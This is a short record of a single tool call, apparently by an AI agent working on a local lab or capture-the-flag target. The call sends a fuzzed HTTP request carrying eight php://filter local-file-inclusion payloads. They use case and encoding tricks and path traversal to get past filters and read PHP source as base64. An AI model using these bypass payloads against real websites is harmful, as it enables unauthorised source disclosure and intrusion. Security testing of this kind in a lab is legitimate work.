# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"max-requests":8,"packet":"GET /post.php?id={{list(php://filter/read=convert.base64-encode/resource=posts/ScriptKiddie.php|php%3A//filter/read=convert.base64-encode/resource=posts/ScriptKiddie.php|%2eph%70://filter/read=convert.base64-encode/resource=posts/ScriptKiddie.php|php://filter/read=convert.base64-encode/resource=%2e%2e/post.php|PHP://filter/read=convert.base64-encode/resource=posts/ScriptKiddie.php|php://FilTER/read=convert.base64-encode/resource=posts/ScriptKiddie.php|pHP://filter/read=convert.base64-encode/resource=posts/ScriptKiddie.php|%70%68%70://filter/read=convert.base64-encode/resource=posts/ScriptKiddie.php)}} HTTP/1.1\r\nHost: 127.0.0.1:32875\r\nUser-Agent: Mozilla/5.0\r\n\r\n","regexp-match":"Post not found|[A-Za-z0-9+/]{30,}"},"identifier":"php_wrapper_encode_bypass"}
```

